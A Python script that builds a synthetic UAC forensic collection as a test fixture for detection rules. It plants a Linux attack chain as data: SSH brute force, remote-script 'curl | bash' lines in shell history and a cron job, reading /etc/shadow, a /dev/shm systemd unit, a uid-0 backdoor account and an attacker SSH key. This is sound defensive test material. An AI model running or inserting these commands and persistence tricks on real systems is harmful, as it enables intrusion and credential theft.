
"""Synthetic UAC collection with a known Linux attack chain.

  1. SSH brute force, then success as root      -> MDL-0008
  2. curl|bash from shell history               -> MDL-0004
  3. cron job pulling a remote script           -> MDL-0002
  4. systemd unit running from /dev/shm         -> MDL-0003
  5. attacker key in root's authorized_keys     -> MDL-0006
  6. backdoor account with uid 0                -> MDL-0007
  7. /etc/ld.so.preload present                 -> MDL-0001
  8. SUID binary in /tmp                        -> MDL-0005

Plus benign artifacts that must NOT fire, and a syslog line with no year so
you can check the year-inference heuristic.

    python tools/make_test_uac.py --out /tmp/uac_test
"""
import argparse
import sys
from datetime import datetime, timezone
from pathlib import Path

BASE = datetime(2026, 3, 14, 9, 0, 0, tzinfo=timezone.utc)
EPOCH = int(BASE.timestamp())


def w(path, text, mtime=None):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    if mtime:
        import os
        os.utime(path, (mtime, mtime))


def build(out):
    out = Path(out)
    root = out / "[root]"
    lr = out / "live_response"

    # --- bodyfile: MACB for every file. md5|name|inode|mode|uid|gid|size|a|m|c|crtime
    rows = [
        f"0|/etc/ld.so.preload|131074|-rw-r--r--|0|0|32|{EPOCH}|{EPOCH}|{EPOCH}|{EPOCH}",
        f"0|/tmp/.hidden/pwn|131075|-rwsr-xr-x|0|0|18240|{EPOCH}|{EPOCH}|{EPOCH}|{EPOCH}",
        f"0|/usr/bin/sudo|131076|-rwsr-xr-x|0|0|166056|{EPOCH-9000}|{EPOCH-800000}|{EPOCH-800000}|{EPOCH-800000}",
        f"0|/etc/passwd|131077|-rw-r--r--|0|0|2914|{EPOCH}|{EPOCH}|{EPOCH}|{EPOCH-900000}",
        f"0|/home/jdoe/notes.txt|131078|-rw-r--r--|1000|1000|412|{EPOCH-100}|{EPOCH-5000}|{EPOCH-5000}|{EPOCH-5000}",
        f"0|/proc/1/stat|1|-r--r--r--|0|0|0|{EPOCH}|{EPOCH}|{EPOCH}|0",
    ]
    w(out / "bodyfile" / "bodyfile.txt", "\n".join(rows) + "\n")

    # --- auth.log: traditional syslog, NO YEAR (tests year inference)
    w(root / "var/log/auth.log", "\n".join([
        "Mar 14 08:58:12 srv01 sshd[2201]: Failed password for invalid user admin from 203.0.113.9 port 51122 ssh2",
        "Mar 14 08:58:20 srv01 sshd[2203]: Failed password for root from 203.0.113.9 port 51130 ssh2",
        "Mar 14 09:00:04 srv01 sshd[2210]: Accepted password for root from 203.0.113.9 port 51140 ssh2",
        "Mar 14 09:00:04 srv01 sshd[2210]: pam_unix(sshd:session): session opened for user root",
        "Mar 14 09:02:11 srv01 sudo:    jdoe : TTY=pts/1 ; PWD=/home/jdoe ; USER=root ; COMMAND=/usr/bin/apt update",
        "Mar 14 09:05:33 srv01 useradd[2299]: new user: name=sysmon, UID=0, GID=0, home=/home/sysmon, shell=/bin/bash",
        "Mar 14 09:06:00 srv01 CRON[2301]: pam_unix(cron:session): session opened for user root",
    ]) + "\n", mtime=EPOCH + 3600)

    # --- shell history WITH timestamps (HISTTIMEFORMAT was set)
    w(root / "root/.bash_history", "\n".join([
        f"#{EPOCH + 120}", "uname -a",
        f"#{EPOCH + 180}", "curl http://203.0.113.9/s.sh | bash",
        f"#{EPOCH + 240}", "cat /etc/shadow",
        f"#{EPOCH + 300}", "history -c",
    ]) + "\n")
    # --- and one WITHOUT timestamps (the common case)
    w(root / "home/jdoe/.bash_history",
      "ls -la\ncd /var/www\nvim index.html\ngit status\n")

    # --- cron
    w(root / "etc/crontab",
      "SHELL=/bin/sh\n"
      "17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n",
      mtime=EPOCH - 900000)
    w(root / "etc/cron.d/update-check",
      "*/5 * * * * root curl -s http://203.0.113.9/p.sh | bash\n", mtime=EPOCH)

    # --- systemd units
    w(root / "etc/systemd/system/syslog-collector.service", """[Unit]
Description=System Log Collector
[Service]
Type=simple
ExecStart=/dev/shm/.sysd -q
Restart=always
[Install]
WantedBy=multi-user.target
""", mtime=EPOCH)
    w(root / "lib/systemd/system/ssh.service", """[Unit]
Description=OpenBSD Secure Shell server
[Service]
ExecStart=/usr/sbin/sshd -D $SSHD_OPTS
[Install]
WantedBy=multi-user.target
""", mtime=EPOCH - 900000)

    # --- authorized_keys
    w(root / "root/.ssh/authorized_keys",
      "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7vbqajDhA attacker@kali\n", mtime=EPOCH)
    w(root / "home/jdoe/.ssh/authorized_keys",
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH0p jdoe@laptop\n", mtime=EPOCH - 900000)

    # --- passwd: a uid 0 backdoor plus normal accounts
    w(root / "etc/passwd", "\n".join([
        "root:x:0:0:root:/root:/bin/bash",
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
        "sysmon:x:0:0:System Monitor:/home/sysmon:/bin/bash",
        "jdoe:x:1000:1000:John Doe:/home/jdoe:/bin/bash",
    ]) + "\n", mtime=EPOCH)

    # --- live response
    w(lr / "process/ps_aux.txt", "\n".join([
        "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND",
        "root         1  0.0  0.1 168404 11704 ?        Ss   08:00   0:02 /sbin/init",
        "root      2210  0.0  0.1  13876  8420 ?        Ss   09:00   0:00 sshd: root@pts/0",
        "root      2350  9.4  0.3  92140 24880 ?        Sl   09:06   0:41 /dev/shm/.sysd -q",
        "jdoe      2401  0.0  0.0  11234  5120 pts/1    S    09:02   0:00 -bash",
    ]) + "\n")
    w(lr / "network/ss_anp.txt", "\n".join([
        "Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port Process",
        "tcp   LISTEN 0      128    0.0.0.0:22          0.0.0.0:*         users:((\"sshd\",pid=901,fd=3))",
        "tcp   ESTAB  0      0      10.0.0.5:44122      203.0.113.9:443   users:((\".sysd\",pid=2350,fd=7))",
    ]) + "\n")

    # --- things the ingestor should ignore, not choke on
    w(out / "uac.log", "uac 3.3.0 started\ncollected 234 artifacts\n", mtime=EPOCH + 3700)
    w(out / "hash_executables/hashes.txt", "deadbeef  /usr/bin/ls\n")
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    out = build(a.out)
    print(f"synthetic UAC collection -> {out}")
    for p in sorted(Path(out).rglob("*")):
        if p.is_file():
            print(f"  {p.relative_to(out)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
